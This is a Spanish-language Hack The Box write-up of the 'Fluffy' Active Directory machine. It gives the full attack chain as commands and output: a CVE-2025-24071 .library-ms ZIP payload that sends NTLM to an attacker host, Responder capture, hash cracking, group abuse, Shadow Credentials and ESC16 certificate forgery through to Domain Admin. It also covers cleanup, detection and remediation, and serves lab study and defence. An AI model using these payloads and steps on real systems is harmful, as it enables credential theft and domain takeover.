---
title: "HTB — Fluffy"
date: 2026-12-17 15:00:00 -0500
categories: [Writeups, HTB]
tags: [htb, windows, ad, smb, cve-2025-24071, ntlm, responder, bloodhound, bloodyad, shadow-credentials, adcs, certipy, esc16, privesc]
logo: logo.png
image:
  path: banner.png
  alt: "Fluffy — Hack The Box"
description: "Assumed breach en Active Directory: un ZIP con un .library-ms (CVE-2025-24071) en un share escribible nos da el hash NTLMv2 de p.agila, grupos anidados con GenericWrite sobre las cuentas de servicio, Shadow Credentials y ESC16 en la CA hasta Domain Admin."
---

## Resumen

| Campo | Valor |
| --- | --- |
| Plataforma | Hack The Box |
| SO | Windows (controlador de dominio) |
| Dificultad | Fácil |
| IP | `<IP_FLUFFY>` |
| Dominio | `fluffy.htb` |
| Técnicas | Assumed breach · SMB con escritura · CVE-2025-24071 (`.library-ms` en un ZIP) · Responder + NTLMv2 · BloodHound · Grupos anidados · GenericAll / GenericWrite · Shadow Credentials · AD CS ESC16 · Pass-the-hash |

Fluffy empieza con credenciales de un usuario de dominio, `j.fleischman`, que puede escribir en el recurso compartido `IT`. Ahí hay un PDF con la lista de parches pendientes del servidor, y esa lista es la pista: uno de ellos es **CVE-2025-24071**, el fallo del Explorador de Windows que manda la autenticación NTLM a un servidor SMB externo en cuanto se extrae un ZIP con un archivo `.library-ms` dentro. Dejamos el ZIP en `IT`, alguien lo abre y Responder recoge el NTLMv2 de `p.agila`, que se crackea con rockyou.

`p.agila` no entra por WinRM, pero BloodHound enseña un camino con dos grupos: su grupo tiene `GenericAll` sobre `Service Accounts`, y `Service Accounts` tiene `GenericWrite` sobre las tres cuentas de servicio. Nos metemos en el grupo y usamos **Shadow Credentials** para sacar el hash NT de `winrm_svc` (user) y de `ca_svc`. Con `ca_svc`, Certipy encuentra que la CA tiene desactivada la extensión de seguridad del SID: es **ESC16**. Le cambiamos el UPN a `ca_svc` por `administrator`, pedimos un certificado, devolvemos el UPN a su sitio y nos autenticamos con el certificado como `Administrator`.

> [!note] Cadena de ataque
> `j.fleischman` (credenciales dadas) → share `IT` con escritura + `Upgrade_Notice.pdf` → CVE-2025-24071: ZIP con `.library-ms` → Responder → NTLMv2 de `p.agila` → hashcat → BloodHound: `Service Account Managers` → GenericAll → `Service Accounts` → GenericWrite → `winrm_svc`, `ca_svc` → Shadow Credentials → hash NT de `winrm_svc` (user) y de `ca_svc` → ESC16: UPN de `ca_svc` = `administrator` → certificado → restaurar UPN → `certipy auth` → hash NT de `Administrator` → Domain Admin.

## Reconocimiento

El primer escaneo devolvió todos los puertos como filtrados porque el host no responde al ping. Con `-Pn` sale lo de siempre en un DC:

```bash
sudo nmap -p- --min-rate 5000 -sS -Pn -n -oN all-ports.txt <IP_FLUFFY>
nmap -sCV -Pn -p53,88,139,389,445,464,593,636,3268,3269,5985,9389 -oN services.txt <IP_FLUFFY>
```

| Puerto | Servicio | Notas |
| --- | --- | --- |
| 53/tcp | DNS | |
| 88/tcp | Kerberos | |
| 139, 445/tcp | SMB | |
| 389, 636, 3268, 3269/tcp | LDAP / LDAPS / Global Catalog | Dominio `fluffy.htb`, host `DC01` |
| 464/tcp | kpasswd | |
| 593/tcp | RPC sobre HTTP | |
| 5985/tcp | WinRM | |
| 9389/tcp | AD Web Services | |

Añadimos el dominio y el DC a `/etc/hosts`. Más adelante, sin esta línea, Certipy fallaba con `socket connection error ... [Errno 113] No route to host` al usar `dc01.fluffy.htb` como objetivo:

```bash
echo '<IP_FLUFFY> fluffy.htb dc01.fluffy.htb' | sudo tee -a /etc/hosts
```

### SMB con las credenciales dadas

```bash
nxc smb <IP_FLUFFY> -u j.fleischman -p '<PASS_JFLEISCHMAN>' --shares
nxc smb <IP_FLUFFY> -u j.fleischman -p '<PASS_JFLEISCHMAN>' --users
```

```text
SMB  <IP_FLUFFY>  445  DC01  [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:None) (Null Auth:True)
```

| Share | Permisos |
| --- | --- |
| `ADMIN$`, `C$` | — |
| `IPC$`, `NETLOGON`, `SYSVOL` | READ |
| `IT` | **READ, WRITE** |

Usuarios del dominio (además de los integrados): `ca_svc`, `ldap_svc`, `winrm_svc`, `p.agila`, `j.coffey` y `j.fleischman`. Tres cuentas de servicio, y una se llama `ca_svc`: ya apunta a que hay una CA de AD CS.

## Foothold: CVE-2025-24071

### Lo que hay en `IT`

```bash
smbclient //<IP_FLUFFY>/IT -U 'fluffy.htb/j.fleischman%<PASS_JFLEISCHMAN>'
smb: \> ls
  Everything-1.4.1.1026.x64            D        0  ...
  Everything-1.4.1.1026.x64.zip        A  1827464  ...
  KeePass-2.58                         D        0  ...
  KeePass-2.58.zip                     A  3225346  ...
  Upgrade_Notice.pdf                   A   169963  ...
smb: \> get Upgrade_Notice.pdf
```

El share tiene los instaladores de **Everything** y **KeePass** (carpetas y ZIP) y un `Upgrade_Notice.pdf`. El PDF es un aviso del departamento de IT con las vulnerabilidades que afectan al servidor y que se van a parchear:

- CVE-2025-24996
- CVE-2025-24071
- CVE-2025-46785
- CVE-2025-29968
- CVE-2025-21193
- CVE-2025-3445

> [!tip] Leer los documentos del share
> Una lista de parches pendientes es, literalmente, una lista de vulnerabilidades sin parchear. Antes de buscar exploits a ciegas, buscar qué hace cada CVE y cuál encaja con lo que tenemos: aquí, un share en el que podemos escribir.

### Por qué funciona

CVE-2025-24071 (y su gemelo CVE-2025-24054) es un fallo del Explorador de Windows. Un archivo `.library-ms` es un XML que describe una "biblioteca" de Windows, y puede apuntar a una ubicación de red. Cuando ese archivo viene dentro de un ZIP o un RAR y se extrae, el Explorador lo procesa en el acto para mostrarlo, sin que nadie lo abra, y se conecta por SMB a la ruta que contiene. Esa conexión lleva la autenticación NTLM del usuario. Si la ruta es `\\<IP_ATACANTE>\...`, el hash NTLMv2 llega a nosotros.

El `.library-ms` es poca cosa:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\<IP_ATACANTE>\shared</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

### Explotación

La PoC de `0x6rss` genera el ZIP con el `.library-ms` dentro. Pide un nombre de archivo y la IP a la que apuntar:

```bash
git clone https://github.com/0x6rss/CVE-2025-24071_PoC
cd CVE-2025-24071_PoC
python3 poc.py
# Enter your file name: documents
# Enter IP (EX: 192.168.1.162): <IP_ATACANTE>
# completed → exploit.zip
```

Ponemos Responder a escuchar en la interfaz de la VPN y subimos el ZIP a `IT`:

```bash
sudo responder -I tun0
```

```bash
smbclient //<IP_FLUFFY>/IT -U 'fluffy.htb/j.fleischman%<PASS_JFLEISCHMAN>' -c 'put exploit.zip'
```

Al cabo de unos segundos, un usuario de la máquina "extrae" el ZIP y Responder recibe la conexión:

```text
[SMB] NTLMv2-SSP Client   : <IP_FLUFFY>
[SMB] NTLMv2-SSP Username : FLUFFY\p.agila
[SMB] NTLMv2-SSP Hash     : p.agila::FLUFFY:bd6d6e9349e104aa:<...>
```

Un NTLMv2 no sirve para pass-the-hash, pero sí se puede crackear:

```bash
hashcat -m 5600 p.agila.hash /usr/share/wordlists/rockyou.txt
```

Sale con rockyou: `p.agila:<PASS_PAGILA>`.

```bash
nxc smb   <IP_FLUFFY> -u p.agila -p '<PASS_PAGILA>'   # [+]
nxc winrm <IP_FLUFFY> -u p.agila -p '<PASS_PAGILA>'   # [-] fluffy.htb\p.agila:<PASS_PAGILA>
```

Credenciales válidas, pero sin shell. Toca mirar qué puede hacer en el dominio.

## BloodHound: los grupos anidados

```bash
bloodhound-python -u p.agila -p '<PASS_PAGILA>' -d fluffy.htb -ns <IP_FLUFFY> -c All --zip
```

> [!warning] `bloodhound-python` roto por `cryptography`
> La primera vez falló al importar `cryptography`. La causa: otra herramienta instalada antes con `pip --user` había dejado una versión distinta de `cryptography` en `~/.local/lib/python3*/site-packages`, que tiene prioridad sobre la del sistema. Se arregla desinstalando la del usuario (`pip uninstall --user cryptography` o borrando esa carpeta) o, mejor, instalando cada herramienta en su propio entorno con `pipx` o un `venv`.

Marcando `p.agila` como *Owned* y mirando *Outbound Object Control*, el camino aparece en dos saltos:

```text
p.agila ──MemberOf──▶ Service Account Managers
Service Account Managers ──GenericAll──▶ Service Accounts (grupo)
Service Accounts ──GenericWrite──▶ winrm_svc, ldap_svc, ca_svc
```

`p.agila` no tiene permisos directos sobre las cuentas de servicio, pero su grupo controla por completo el grupo `Service Accounts`, y ese grupo puede escribir en las tres cuentas. Con `GenericAll` sobre un grupo podemos añadirnos a él:

```bash
bloodyAD --host <IP_FLUFFY> -d fluffy.htb -u p.agila -p '<PASS_PAGILA>' add groupMember 'Service Accounts' p.agila
# [+] p.agila added to Service Accounts
```

## Shadow Credentials: `winrm_svc` y `ca_svc`

Con `GenericWrite` sobre una cuenta hay dos caminos habituales: Kerberoast dirigido (poner un SPN y crackear el TGS) o **Shadow Credentials**. El segundo no depende de que la contraseña sea débil.

La idea: el atributo `msDS-KeyCredentialLink` guarda claves públicas que el usuario puede usar para autenticarse con PKINIT (es lo que usa Windows Hello for Business). Si podemos escribir en ese atributo, añadimos una clave nuestra, pedimos un TGT con el certificado correspondiente y, con PKINIT, el KDC nos devuelve también el hash NT de la cuenta (vía U2U). Certipy hace todo eso y luego quita la clave que añadió.

Kerberos exige que el reloj esté sincronizado con el DC, y aquí iba 7 horas por delante:

```bash
sudo timedatectl set-ntp off
sudo ntpdate <IP_FLUFFY>
# ... time stepped by 25200.46...
```

```bash
certipy-ad shadow auto -u p.agila@fluffy.htb -p '<PASS_PAGILA>' -account winrm_svc -dc-ip <IP_FLUFFY> -target dc01.fluffy.htb
# [*] Targeting user 'winrm_svc'
# [*] Successfully added Key Credential with device ID ... to the Key Credentials for 'winrm_svc'
# [*] Got TGT
# [*] Trying to retrieve NT hash for 'winrm_svc'
# [*] Restoring the old Key Credentials for 'winrm_svc'
# [*] NT hash for 'winrm_svc': <NT_HASH_WINRM_SVC>
```

`winrm_svc` está en *Remote Management Users*:

```bash
evil-winrm -i <IP_FLUFFY> -u winrm_svc -H <NT_HASH_WINRM_SVC>
```

La flag de user está en el escritorio de `winrm_svc`.

Lo mismo para `ca_svc`, que es la cuenta que nos interesa para la CA:

```bash
certipy-ad shadow auto -u p.agila@fluffy.htb -p '<PASS_PAGILA>' -account ca_svc -dc-ip <IP_FLUFFY> -target dc01.fluffy.htb
# [*] NT hash for 'ca_svc': <NT_HASH_CA_SVC>
```

## Escalada: AD CS ESC16

### Encontrar la vulnerabilidad

```bash
certipy-ad find -u ca_svc@fluffy.htb -hashes :<NT_HASH_CA_SVC> -dc-ip <IP_FLUFFY> -vulnerable -stdout
```

Ninguna plantilla sale vulnerable, pero la propia CA sí:

```text
Certificate Authorities
  0
    CA Name                             : fluffy-DC01-CA
    DNS Name                            : DC01.fluffy.htb
    ...
    Web Enrollment
      HTTP                              : Enabled: False
      HTTPS                             : Enabled: False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Disabled Extensions                 : 1.3.6.1.4.1.311.25.2
    ...
    [!] Vulnerabilities
      ESC16                             : Security Extension is disabled.
Certificate Templates                   : [!] Could not find any certificate templates
```

### Por qué es grave

Desde los parches de mayo de 2022 (KB5014754), la CA mete en cada certificado una extensión con el **SID** de la cuenta que lo pidió (OID `1.3.6.1.4.1.311.25.2`, `szOID_NTDS_CA_SECURITY_EXT`). Al autenticarse con el certificado, el KDC usa ese SID para saber a qué cuenta pertenece, en lugar de fiarse del UPN que aparece en el certificado.

ESC16 es cuando la CA tiene esa extensión **desactivada para todas las plantillas**. Los certificados salen sin SID, y si el DC no está en modo de *Full Enforcement*, el KDC vuelve al mapeo antiguo: busca la cuenta por el **UPN** del certificado. Y el UPN lo copia la CA del atributo `userPrincipalName` de quien lo pide.

Así que si podemos cambiar el UPN de una cuenta que puede pedir certificados (y `GenericWrite` sobre `ca_svc` lo permite), la ponemos como `administrator`, pedimos un certificado de la plantilla `User` y el certificado dirá "soy administrator".

> [!note] ¿Por qué `administrator` y no `administrator@fluffy.htb`?
> El UPN `administrator@fluffy.htb` no existe como tal en la cuenta `Administrator` (no tiene UPN puesto), así que no hay conflicto de unicidad al ponérselo a `ca_svc` como `administrator` sin dominio. Al autenticarse, el KDC no encuentra ninguna cuenta con ese UPN y cae al `sAMAccountName`, que sí es `Administrator`.

### Explotación

**1. Cambiar el UPN de `ca_svc`** (con `p.agila`, que tiene `GenericWrite` sobre ella a través de `Service Accounts`):

```bash
certipy-ad account -u p.agila@fluffy.htb -p '<PASS_PAGILA>' -dc-ip <IP_FLUFFY> -user ca_svc -upn administrator update
# [*] Updating user 'ca_svc':
#     userPrincipalName                   : administrator
# [*] Successfully updated 'ca_svc'
```

**2. Pedir un certificado como `ca_svc`** con la plantilla `User`. El primer intento falló:

```text
[-] Got error: The NETBIOS connection with the remote host timed out.
```

Indicando la IP del objetivo y subiendo el timeout funcionó:

```bash
certipy-ad req -u ca_svc@fluffy.htb -hashes :<NT_HASH_CA_SVC> -dc-ip <IP_FLUFFY> \
  -target dc01.fluffy.htb -target-ip <IP_FLUFFY> -timeout 30 \
  -ca fluffy-DC01-CA -template User
# [*] Request ID is 21
# [*] Successfully requested certificate
# [*] Got certificate with UPN 'administrator'
# [*] Certificate has no object SID
# [*] Wrote certificate and private key to 'administrator.pfx'
```

Las dos líneas clave: el UPN es `administrator` y el certificado **no tiene SID**. Eso es ESC16 en una frase.

**3. Devolver el UPN de `ca_svc` a su valor original.** Si no, al autenticarnos el KDC encuentra a `ca_svc` con UPN `administrator` y el certificado acaba mapeado a ella; Certipy lo detecta y se queja con un `Name mismatch`:

```bash
certipy-ad account -u p.agila@fluffy.htb -p '<PASS_PAGILA>' -dc-ip <IP_FLUFFY> -user ca_svc -upn ca_svc@fluffy.htb update
```

> [!warning] La máquina se limpia sola
> La primera vez este paso falló:
>
> ```text
> [-] User 'P.AGILA' doesn't have permission to update these attributes on 'ca_svc'
> ```
>
> Una tarea de limpieza de la máquina había sacado a `p.agila` de `Service Accounts`, y con eso perdía el `GenericWrite` sobre `ca_svc`. Como el UPN seguía siendo `administrator`, el `certipy auth` de después falló con `[-] Name mismatch between certificate and user 'administrator'`. Bastó con volver a añadirla con `bloodyAD add groupMember`, repetir el `update` (`Successfully updated 'ca_svc'`) y autenticarse de nuevo. Si un permiso que funcionaba hace diez minutos deja de funcionar, comprobar los grupos antes de pensar en otra cosa.

**4. Autenticarse con el certificado:**

```bash
certipy-ad auth -pfx administrator.pfx -username administrator -domain fluffy.htb -dc-ip <IP_FLUFFY>
# [*] Certificate identities:
# [*]     SAN UPN: 'administrator'
# [*] Using principal: 'administrator@fluffy.htb'
# [*] Got TGT
# [*] Saving credential cache to 'administrator.ccache'
# [*] Trying to retrieve NT hash for 'administrator'
# [*] Got hash for 'administrator@fluffy.htb': aad3b435b51404eeaad3b435b51404ee:<NT_HASH_ADMIN>
```

**5. Pass-the-hash:**

```bash
evil-winrm -i <IP_FLUFFY> -u Administrator -H <NT_HASH_ADMIN>
```

Somos Administrator del dominio. La flag de root está en el escritorio de `Administrator`.

## Limpieza

- Quitar a `p.agila` del grupo `Service Accounts` (si la tarea de la máquina no lo ha hecho ya):

  ```bash
  bloodyAD --host <IP_FLUFFY> -d fluffy.htb -u p.agila -p '<PASS_PAGILA>' remove groupMember 'Service Accounts' p.agila
  ```

- Borrar `exploit.zip` del share `IT`.
- Comprobar que el UPN de `ca_svc` vuelve a ser `ca_svc@fluffy.htb` (ya restaurado en el paso 3) y que `msDS-KeyCredentialLink` de `winrm_svc` y `ca_svc` no conserva claves nuestras (`certipy shadow auto` las restaura solo).
- El certificado emitido a nombre de `administrator` sigue siendo válido hasta que caduque: en un pentest real, pedir al cliente que lo **revoque** en la CA.
- En la máquina atacante: borrar `administrator.pfx`, `administrator.ccache`, el hash de `p.agila`, el zip de BloodHound y la salida de Certipy; volver a activar la hora automática con `sudo timedatectl set-ntp on`.

## Lecciones aprendidas

- **`-Pn` en Windows.** Si nmap dice que el host está caído o todo filtrado, el ping está bloqueado.
- **Leer lo que hay en los shares.** Una lista de CVE sin parchear es la pista de la máquina.
- **Share escribible + vulnerabilidad de cliente = hashes NTLM.** `.library-ms` (CVE-2025-24071), `.scf`, `.url`, `.lnk`: si alguien navega por esa carpeta, su Windows se autentica contra nosotros.
- **NTLMv2 se crackea, no se pasa.** `hashcat -m 5600`.
- **Mirar los grupos anidados en BloodHound.** Ni `p.agila` ni su grupo tienen permisos sobre las cuentas de servicio; el permiso está un grupo más allá.
- **GenericAll sobre un grupo = puedo meterme en él.**
- **GenericWrite sobre una cuenta = Shadow Credentials** (o Kerberoast dirigido). Shadow Credentials da el hash NT sin depender de que la contraseña sea débil.
- **`certipy find -vulnerable` también revisa la CA,** no solo las plantillas. ESC16 está en `Disabled Extensions`.
- **En ESC16, restaurar el UPN antes de `certipy auth`.** Si no, `Name mismatch`.
- **`/etc/hosts` con el FQDN del DC** antes de usar Certipy, y `-target-ip` + `-timeout` si el RPC se cuelga.
- **Las limpiezas de la máquina pueden revertir lo que hicimos.** Volver a comprobar los grupos cuando algo deja de funcionar.
- **Herramientas de Python en entornos separados** (`pipx`, `venv`) para que un `pip --user` no rompa otra.

## Cadena de ataque

```text
nmap -Pn → DC (53, 88, 139, 389, 445, 464, 593, 636, 3268/9, 5985, 9389) → fluffy.htb / dc01
  → j.fleischman (credenciales dadas) → nxc --shares: IT READ,WRITE · --users: ca_svc, ldap_svc, winrm_svc, p.agila…
  → IT: Everything, KeePass, Upgrade_Notice.pdf → lista de CVE → CVE-2025-24071
  → poc.py → exploit.zip (.library-ms → \\<IP_ATACANTE>\shared) → put en IT
  → responder -I tun0 → NTLMv2 de p.agila → hashcat -m 5600 → <PASS_PAGILA>
  → p.agila sin WinRM → bloodhound-python -c All
  → Service Account Managers GenericAll Service Accounts → bloodyAD add groupMember
  → Service Accounts GenericWrite winrm_svc / ca_svc
  → ntpdate (+7 h) → certipy shadow auto → <NT_HASH_WINRM_SVC> → evil-winrm -H (user)
  → certipy shadow auto → <NT_HASH_CA_SVC>
  → certipy find -vulnerable → fluffy-DC01-CA: Disabled Extensions 1.3.6.1.4.1.311.25.2 → ESC16
  → certipy account update: UPN ca_svc = administrator
  → certipy req -template User → administrator.pfx (sin SID)
  → certipy account update: UPN ca_svc = ca_svc@fluffy.htb
  → certipy auth → <NT_HASH_ADMIN> → evil-winrm -H → Domain Admin
```

## Visión defensiva

- **Detección:** conexiones SMB salientes desde servidores o estaciones hacia IP externas o desconocidas (el disparador de CVE-2025-24071); archivos `.library-ms`, `.scf`, `.url` o `.lnk` dentro de comprimidos en recursos compartidos; cambios de pertenencia a grupos privilegiados o de servicio (eventos 4728/4732/4756); escrituras en `msDS-KeyCredentialLink` (5136) seguidas de una autenticación PKINIT (4768 con datos de certificado) de cuentas que no usan Windows Hello; cambios de `userPrincipalName` (5136) seguidos de una emisión de certificado (4886/4887 en la CA) y de un cambio de vuelta; certificados emitidos sin la extensión de SID.
- **Mitigación:** aplicar los parches de marzo de 2025 (CVE-2025-24071/24054) y bloquear SMB saliente (TCP 445) hacia Internet; no permitir escritura en shares a usuarios que no la necesitan; reactivar la extensión `szOID_NTDS_CA_SECURITY_EXT` en la CA y poner los DC en *Full Enforcement* (`StrongCertificateBindingEnforcement = 2`); revisar las ACL de AD, sobre todo los permisos que se heredan por grupos anidados; contraseñas robustas para todos los usuarios.

## Remediación

| Hallazgo | Riesgo | Recomendación |
| --- | --- | --- |
| Servidor vulnerable a CVE-2025-24071 (fuga de NTLM al extraer un ZIP) | Alto | Aplicar el parche; bloquear SMB saliente hacia redes externas; firma SMB obligatoria |
| `j.fleischman` puede escribir en el share `IT` | Medio | Permisos de escritura solo para quien los necesita; revisar los shares periódicamente |
| Lista de vulnerabilidades sin parchear accesible en un share | Medio | No publicar información de vulnerabilidades en recursos accesibles a todo el dominio |
| Contraseña de `p.agila` crackeable con rockyou | Alto | Política de contraseñas robusta y comprobación contra listas de contraseñas filtradas |
| `Service Account Managers` tiene GenericAll sobre `Service Accounts`, que tiene GenericWrite sobre las cuentas de servicio | Alto | Revisar los permisos delegados; usar gMSA para las cuentas de servicio; auditar ACL con BloodHound de forma periódica |
| Escritura en `msDS-KeyCredentialLink` posible (Shadow Credentials) | Alto | Quitar GenericWrite innecesarios; monitorizar cambios en ese atributo |
| CA con la extensión de seguridad del SID desactivada (ESC16) | Crítico | Quitar `1.3.6.1.4.1.311.25.2` de `DisableExtensionList` en la CA; DC en *Full Enforcement*; revocar los certificados emitidos sin SID |
| Pass-the-hash de `Administrator` por WinRM | Alto | Añadir las cuentas privilegiadas a *Protected Users*, usar LAPS y un modelo de niveles (tiering) para administradores |

## Referencias

- [Fluffy — Hack The Box](https://app.hackthebox.com/machines/Fluffy)
- [CVE-2025-24071 — Microsoft](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-24071)
- [CVE-2025-24071 PoC — 0x6rss](https://github.com/0x6rss/CVE-2025-24071_PoC)
- [Certipy](https://github.com/ly4k/Certipy)
- [Certipy wiki — ESC16](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally)
- [bloodyAD](https://github.com/CravateRouge/bloodyAD)
- [Shadow Credentials — The Hacker Recipes](https://www.thehacker.recipes/ad/movement/kerberos/shadow-credentials)
- [KB5014754 — Certificate-based authentication changes on Windows domain controllers](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
